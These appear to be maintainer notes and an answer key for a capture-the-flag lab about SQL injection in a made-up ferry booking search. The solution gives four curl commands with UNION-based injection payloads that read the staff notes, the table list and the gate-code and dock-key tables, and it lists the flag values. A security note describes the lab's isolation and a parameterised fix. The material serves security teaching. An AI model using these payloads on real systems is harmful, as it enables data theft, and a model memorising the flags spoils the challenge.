# Maintainer notes

## Solution

``` bash
curl -sg 'http://127.0.0.1:8080/search?route=zz%25%27%20UNION%20SELECT%209%2C%20author%2C%20note%2C%200%20FROM%20staff_notes%20--%20'
curl -sg "http://127.0.0.1:8080/search?route=zz%25%27%20UNION%20SELECT%209%2C%20table_name%2C%20table_schema%2C%200%20FROM%20information_schema.tables%20WHERE%20table_schema%3D%27ferry%27%20--%20"
curl -sg "http://127.0.0.1:8080/search?route=zz%25%27%20UNION%20SELECT%209%2C%20code%2C%20id%2C%200%20FROM%20gate_codes%20--%20"
curl -sg "http://127.0.0.1:8080/search?route=zz%25%27%20UNION%20SELECT%209%2C%20key_value%2C%20key_name%2C%200%20FROM%20dock_keys%20--%20"
```

The search builds `... LIKE '%TERM%' ORDER BY id`. A term that starts with
`zz%'` closes the pattern, the UNION adds rows of its own, and `-- ` comments
out the rest.

-   `staff-note`: the audit reference, in the staff notes.
-   `staff-note`: `HACKIN{cae37bc232897a5ca92613390edcf207}`, in the staff notes.
-   `gate-codes`: `HACKIN{1741d884f139e753e7b8c40e9b50c824}`, the code of the pier
    gate, in the table `gate_codes`, whose name is listed in
    `information_schema.tables`.
-   `dock-key`: `HACKIN{befb3d4cc96012f43ebb83c8bd0fd12e}`, the key of the ferry dock, in the table `dock_keys`, which
    is listed there too.

## Security note

The weakness is SQL injection through a search, in a made-up application. The
database account can read only its three tables. It is reachable only by the
web service, through the lab's internal network, and the lab has no route
outside. Names, codes, and passwords are made up. The sound version is
`example-apps/booking-service`, which carries its values as parameters.
